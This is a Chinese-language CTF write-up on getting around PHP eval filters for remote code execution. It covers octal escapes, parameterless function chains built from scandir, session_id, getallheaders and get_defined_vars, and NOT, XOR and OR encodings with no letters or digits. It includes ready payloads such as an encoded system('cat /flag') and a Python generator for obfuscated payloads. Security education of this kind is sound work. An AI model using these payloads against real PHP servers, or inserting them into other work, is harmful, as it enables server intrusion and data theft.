---
link: 'rcerao-guo'
title: RCE绕过
date: 2026-11-29 22:03:12
updated: 2026-11-29 22:03:12
tags:
  - web
draft: false
catalog: true
cover: https://img.yuexianxian.top/blog%5C/mmexport1781170163388.jpg
categories:
  - web
---

## 只限制不能输入字母 RCE 绕过
碰到这种题目我们一般可以使用 ANSI-C 风格的转义，格式就是 `$'...'` ，省略号中用八进制表示（一般都是用的 8 进制来绕过）。
比如说： cat /flag
我们可以转义为：`$'\143\141\164' $'\57\146\154\141\147'`
这样我们便可以达到绕过效果，贴一道题目吧
![](https://img.yuexianxian.top/blog%5C/bd714a18-d648-493c-87a1-62174a8d1aa2.png)

这道题目过滤了所有的字母，但是我们发现他没有过滤数字，那么我们便用数字来达到绕过的效果
直接写出 payload：`cmd=$'\143\141\164' $'\57\146\154\141\147\56\164\170\164'`


## 无参数 RCE 绕过
### 什么叫无参数？
```plain
if(';' === preg_replace('/[^\W]+\((?R)?\)/', '', $_GET['star'])) {  
eval($_GET['star']);  
}
```
看到上面这一行代码，我们来解析一下
`preg_replace('/[^\W]+\((?R)?\)/', '', $_GET['star'])'`
`[^\W]+`这是正则匹配数字、字母和下划线等价于`[^A-Za-z0-9_]`这个，匹配无数次
`\((?R)?\)`  ()前的斜杠是转义符号(()在正则中表示分组的意思，所以要用转义符号转义)，(?R)？表示递归整个模式，一直到匹配到最后将所匹配的全部全部换为空格

如果括号内没有参数，我们便可以在正则的匹配下只剩下；，然后执行我们的命令，如果有参数就会剩下一些字母

```举个例子：

a(b(c()));可以使用，但是a('b')或者a('b','c')这种含有参数的都不能使用

所以我们要使用无参数的函数进行文件读取或者命令执行
```

简而言之来说就是要使用不带参数的函数


所以在这种题目中，我们要找到能够查看目录文件的函数并且不带参数

这是 payload 所需的函数
```plain
scandir() :将返回当前目录中的所有文件和目录的列表。返回的结果是一个数组，其中包含当前目录下的所有文件和目录名称（glob()可替换）  
localeconv() ：返回一包含本地数字及货币格式信息的数组。（但是这里数组第一项就是‘.’，这个.的用处很大）  
current() ：返回数组中的单元，默认取第一个值。pos()和current()是同一个东西  
getcwd() :取得当前工作目录  
dirname():函数返回路径中的目录部分(去掉路径的最后一部分，获取其父级目录)
array_flip() :交换数组中的键和值，成功时返回交换后的数组  
array_rand() :从数组中随机取出一个或多个单元，只能提取键名，所以经常和array_flip()一起用
array_reverse():将数组内容反转  
strrev():用于反转给定字符串  
getcwd()：获取当前工作目录路径  
dirname() ：函数返回路径中的目录部分。  
chdir() ：函数改变当前的目录。  
eval()、assert()：命令执行  
highlight_file()、show_source()、readfile()：读取文件内容
var_dump()输出一个或多个变量的详细结构信息，如果是数组或对象，还会递归地展开显示其内部结构
```


### 运用方法
#### scandir()的使用
scandir(‘.’)是返回当前目录，用无参数的思路，我们要代替“.”，那么我们就可以靠 localeconv() ，它返回的数组第一个就是‘.’，current()取第一个值，那么 current(localeconv())就能构造一个‘.’,那么以下就是一个简单的返回查看当前目录下文件的 payload：
`?参数=var_dump(scandir(current(localeconv())));`

数组移动操作：
```plain
end() ： 将内部指针指向数组中的最后一个元素，并输出  
next() ：将内部指针指向数组中的下一个元素，并输出  
prev() ：将内部指针指向数组中的上一个元素，并输出  
reset() ： 将内部指针指向数组中的第一个元素，并输出  
each() ： 返回当前元素的键名和键值，并将内部指针向前移动
```


#### 方法一：scandir() 最常规的通解
我们使用最为常规的一种方法，这里我们看到 BuuCTF [GXYCTF2019]禁止套娃
前面的找到源代码部分就不演示了，感兴趣可以自己去试试，我们直接来源码分析
```plain
<?php

include "flag.php";

echo "flag在哪里呢？<br>";

if(isset($_GET['exp'])){

    if (!preg_match('/data:\/\/|filter:\/\/|php:\/\/|phar:\/\//i', $_GET['exp'])) {

        if(';' === preg_replace('/[a-z,_]+\((?R)?\)/', NULL, $_GET['exp'])) {

            if (!preg_match('/et|na|info|dec|bin|hex|oct|pi|log/i', $_GET['exp'])) {

                // echo $_GET['exp'];

                @eval($_GET['exp']);

            }

            else{

                die("还差一点哦！");

            }

        }

        else{

            die("再好好想想！");

        }

    }

    else{

        die("还想读flag，臭弟弟！");

    }

}

// highlight_file(__FILE__);

?>
```
我们看到这个源码的这里`if(';' === preg_replace('/[a-z,_]+\((?R)?\)/', NULL, $_GET['exp']))`就知道这是一道无参数 RCE 绕过

首先我们便用上文 scandir()查看当前目录，那么用什么代替我们的点呢？没错就是我们的 current(localeconv())

![](https://img.yuexianxian.top/blog%5C/458aa1e7-8078-4a98-9c3c-a70e786332ef.png)
我们可以看到当前目录里面有 flag .php 那我们的目的
便是读取这个文件，看到这个文件在那么靠后的位置，我们便直接倒转这一个数组用 array_reverse()来完成

![](https://img.yuexianxian.top/blog%5C/365cd744-09aa-4268-b9e2-1a0a51862295.png)
然后将指针指到下一个，也就是使用 next()函数完成
![](https://img.yuexianxian.top/blog%5C/18452d36-446a-4a50-98b0-656d1e752e62.png)

最后用 highlight_file()来读取
大致思路就是这样，整理我们的 payload：
`exp=highlight_file(next(array_reverse(scandir(current(localeconv())))));`


#### 方法二：session_id()
使用条件：当请求头中有 cookie 时（或者走投无路手动添加 cookie 头也行，有些 CTF 题不会卡）

首先我们需要开启 session_start()来保证 session_id()的使用，session_id 可以用来获取当前会话 ID，也就是说它可以抓取 PHPSESSID 后面的东西，但是 phpsession 不允许()出现，所以我闷就有两个方法绕过

##### 法一：hex2bin（）
我们自己手动对命令进行十六进制编码，后面在用函数 hex2bin()解码转回去，使得后端实际接收到的是恶意代码。我们把想要执行的命令进行十六进制编码后，替换掉‘Cookie:PHPSESSID=’后面的值
例如我们上传 phpinfo(),我们先将其手动编码：706870696e666f2829
然后我们上传恶意代码：?exp=eval(hex2bin(session_id(session_start())));
此时我们的 Cookie 是：Cookie:PHPSESSID=706870696e666f2829

##### 法二：读文件
这个方法其实和方法一大差不差，只不过我们已经知道了我们想读的文件的名字，那么我们便不需要再将其转换为 16 进制，我们直接读取文件就可以
例题依然是[GXYCTF2019]禁止套娃，在知道文件名为 flag.php 的情况下直接读文件
![](https://img.yuexianxian.top/blog%5C/59f54d3d-3506-4fa3-98ba-d3df5c4b86c2.png)



#### 方法三：getallheaders()
getallheaders()返回当前请求的所有请求头信息，局限于 Apache（apache_request_headers()和 getallheaders()功能相似，可互相替代，不过也是局限于 Apache）

当确定能够返回时，我们就能在数据包最后一行加上一个请求头，写入恶意代码，再用 end()函数指向最后一个请求头，使其执行，payload：`var_dump(end(getallheaders()));`
借用别人的图演示：
![](https://img.yuexianxian.top/blog%5C/cafb7514-b9f4-430c-9751-4dc17a8d464c.png)
sky 是自己添加的请求头， end()指向最后一行的 sky 后的代码，达到 phpinfo 的目的，然后可以进一步去 rce。

#### 方法四：get_defined_vars()
相较于 getallheaders（）更加具有普遍性，它可以回显全局变量`$_GET、$_POST、$_FILES、$_COOKIE，`
返回数组顺序为`$_GET–>$_POST–>$_COOKIE–>$_FILES`
首先确认是否有回显：
`print_r(get_defined_vars());`
假如说原本只有一个参数 a，那么可以多加一个参数 b，后面写入恶意语句，payload：
`a=eval(end(current(get_defined_vars())));&b=system('ls /');`
把 eval 换成 assert 也行 ，能执行 system(‘ls /‘)就行

我们来看一题(QINGCENctf 中的 ezcmd_12)
```plain
<?php  
//flag在flag.php文件中  
error_reporting(0);  
if (isset($_GET['qc'])) {    $qc = $_GET['qc'];  
    if (!preg_match("/['\"\?<>\.\$\{\}:\\\\~^@*\-+=\[\]\,]/", $qc)) {  
        eval($qc);  
    }  
} else {    highlight_file(__FILE__);  
}  
?>
```
我们看到这个过滤了很多的标点，想到我们上面学的，可以用无参数 RCE 的思路解题
payload：`qc=eval(end(current(get_defined_vars())));&1=system('cat flag.php');`
这里我在 end()这里卡了一下，注意，我们上传了两个参数，所以我们必须选则最后面一个参数来作为我们前面一个参数的命令来执行

然后我们查看源代码就可以得到我们想要的 flag


#### 方法五：chdir()&array_rand()赌狗读文件
实在无法 rce，可以考虑目录遍历进行文件读取
利用`getcwd()`获取当前目录：
`var_dump(getcwd());`
结合 dirname()列出当前工作目录的父目录中的所有文件和目录:
`var_dump(scandir(dirname(getcwd())));`
读上一级文件名：
```plain
code=show_source(array_rand(array_flip(scandir(dirname(chdir(dirname(getcwd())))))));    
code=show_source(array_rand(array_flip(scandir(chr(ord(hebrevc(crypt(chdir(next(scandir(getcwd())))))))))));   
code=show_source(array_rand(array_flip(scandir(chr(ord(hebrevc(crypt(chdir(next(scandir(chr(ord(hebrevc(crypt(phpversion())))))))))))))));
```
读根目录:
ord() 函数和 chr() 函数：只能对第一个字符进行转码，ord() 编码，chr)解码，有概率会解码出斜杠读取根目录
`code=print_r(scandir(chr(ord(strrev(crypt(serialize(array())))))));`
要用 chdir()固定，payload：
`code=show_source(array_rand(array_flip(scandir(dirname(chdir(chr(ord(strrev(crypt(serialize(array() )))))))))));`

通过 bp 的 intruder 模块来读到根目录：
![](https://img.yuexianxian.top/blog%5C/eda18733-a6ca-4c38-8904-6d09bacd3afc.png)

![](https://img.yuexianxian.top/blog%5C/01548a26-dff4-4df9-92c2-d316bafc44bb.png)
该知识点参考文章：  
[https://blog.csdn.net/2301_76690905/article/details/133808536](https://blog.csdn.net/2301_76690905/article/details/133808536)

## 无字母数字 RCE 绕过
### 取反绕过
在 php 中~代表着取反符号，我们经常用其来对字符进行取反以此来达到我们的绕过效果
具体的原理：
在取反操作中，我们是先找到字母与数字的 ASCII 码值，然后会用 255 减去它的 ASCII 码值，这样我们的字符所对应的都是高位扩展字符，即不可见字符，不会触发正则表达式匹配
比如发送 phpinfo():
首先取反 phpinfo 然后再进行 url 编码(避免发送时产生错误),然后再取反即可
```plain
<?php
echo urlencode(~'phpinfo')
?>
```
结果是这个%8F%97%8F%96%91%99%90
然后我们的 payload 就是：(~%8F%97%8F%96%91%99%90)();
这里有一个要注意的点：我们在使用取反编码再取反进行绕过时，想要执行我们指定的代码，传入的 payload 必须要满足 **(函数名)()** 这样的形式，否则在取反之前 PHP 解释器 并不知道是要执行一个函数，取反之后就算是一个函数也不会被当作代码执行。
这是没有参数的，那有参数的呢？
我们也是这样构造的，例如:system('cat /flag')
```plain
<?php
echo urlencode(~'system');
echo "////";
echo urlencode(~'cat /flag');
?>
```
然后我们组装起来就是这样
```plain
(~%8C%86%8C%8B%9A%92)(~%9C%9E%8B%DF%D0%99%93%9E%98)；
```
我们来看几道例题：
![](https://img.yuexianxian.top/blog%5C/dd44a956-27e7-45ed-a25c-306ebfddd7ce.png)
我们可以看到这里是过滤了字母与一大堆符号，但是有了我们上文的取反思想，我们可以构造如下 payload 去找根目录里面的文件：
![](https://img.yuexianxian.top/blog%5C/3bae0d1d-e23a-4355-a6da-d4324222c4c4.png)

然后进入 flllllaaaaaaggggggg 这个就行了
最终 payload：`?wllm=(~%8C%86%8C%8B%9A%92)(~%9C%9E%8B%DF%D0%99%93%93%93%93%93%9E%9E%9E%9E%9E%9E%98%98%98%98%98%98%98);`
### 异或绕过
利用 PHP 允许对字符串进行按位异或运算的特性，将两个非字母数字的字符进行异或（`^`），使其底层的 ASCII 码位运算结果正好等于需要的字母。
举个例子：
```plain
var_dump('#'^'|'); //得到字符 _
var_dump('.'^'~'); //得到字符 P    
var_dump('/'^'`'); //得到字符 0    
var_dump('|'^'/'); //得到字符 S    
var_dump('{'^'/'); //得到字符 T    
$__=("#"^"|").("."^"~").("/"^"`").("|"^"/").("{"^"/");  //变量$__值为字符串'_POST'
```
### 或运绕过
利用 PHP 的按位或运算（`|`），将两个精心挑选的非字母数字字符的 ASCII 码进行二进制或操作，拼凑出目标字母。(具体原理就不阐释了)

### 自增绕过
利用 PHP 弱类型隐式转换结合 Perl 风格的字符串自增特性（`++`），先通过特殊符号组合提取出基础字母（如从 `"Array"` 提取 `A` 或 `a`），再通过连续自增推导出所需的函数名。(具体原理就不阐释了)

这是 AI 生成的异或、或运、取反三合一脚本：
```plain
import sys
import urllib.parse

def get_valid_chars():
    valid = set()
    for i in range(256):
        c = chr(i)
        if not c.isalnum():
            valid.add(c)
    return valid

def generate_xor(target_str, valid_chars):
    str1 = ""
    str2 = ""
    for char in target_str:
        found = False
        for c1 in valid_chars:
            c2_ord = ord(char) ^ ord(c1)
            c2 = chr(c2_ord)
            if c2 in valid_chars:
                str1 += "%" + hex(ord(c1))[2:].zfill(2)
                str2 += "%" + hex(ord(c2))[2:].zfill(2)
                found = True
                break
        if not found:
            print(f"Error: Cannot generate XOR for character '{char}'")
            return None, None
    return str1, str2

def generate_or(target_str, valid_chars):
    str1 = ""
    str2 = ""
    for char in target_str:
        found = False
        for c1 in valid_chars:
            for c2 in valid_chars:
                if (ord(c1) | ord(c2)) == ord(char):
                    str1 += "%" + hex(ord(c1))[2:].zfill(2)
                    str2 += "%" + hex(ord(c2))[2:].zfill(2)
                    found = True
                    break
            if found: break
        if not found:
            print(f"Error: Cannot generate OR for character '{char}'")
            return None, None
    return str1, str2

def generate_not(target_str):
    result = ""
    for char in target_str:
        inverted = ~ord(char) & 0xFF 
        result += "%" + hex(inverted)[2:].zfill(2)
    return result

def main():
    print("--- PHP Non-Alphanumeric RCE Generator ---")
    print("Modes: 1. XOR (^), 2. OR (|), 3. NOT (~)")
    
    try:
        mode = input("Select Mode (1/2/3): ").strip()
        func = input("Enter Function (e.g., system): ").strip()
        cmd = input("Enter Command (e.g., ls): ").strip()
    except KeyboardInterrupt:
        sys.exit(0)

    valid_chars = get_valid_chars()
    final_payload = ""

    if mode == '1':
        f1, f2 = generate_xor(func, valid_chars)
        c1, c2 = generate_xor(cmd, valid_chars)
        if f1 and c1: final_payload = f"('{f1}'^'{f2}')('{c1}'^'{c2}');"

    elif mode == '2':
        f1, f2 = generate_or(func, valid_chars)
        c1, c2 = generate_or(cmd, valid_chars)
        if f1 and c1: final_payload = f"('{f1}'|'{f2}')('{c1}'|'{c2}');"

    elif mode == '3':
        f_not = generate_not(func)
        c_not = generate_not(cmd)
        final_payload = f"(~'{f_not}')(~'{c_not}');"

    else:
        print("Invalid mode selected.")
        return

    if final_payload:
        print("\n[+] Original Payload:")
        print("-" * 60)
        print(final_payload)
        print("-" * 60)
        
        url_encoded_payload = urllib.parse.quote(final_payload, safe='%')
        
        print("\n[+] URL Encoded Payload (for HTTP GET/POST):")
        print("-" * 60)
        print(url_encoded_payload)
        print("-" * 60)

if __name__ == "__main__":
    main()
```

此处参考文章[青岑 CTF 有关 WEB 的 WP（一） | 康可 ing](https://blog.yanxisishi.top/2026/qingcen_web_01#ezcmd_12)等


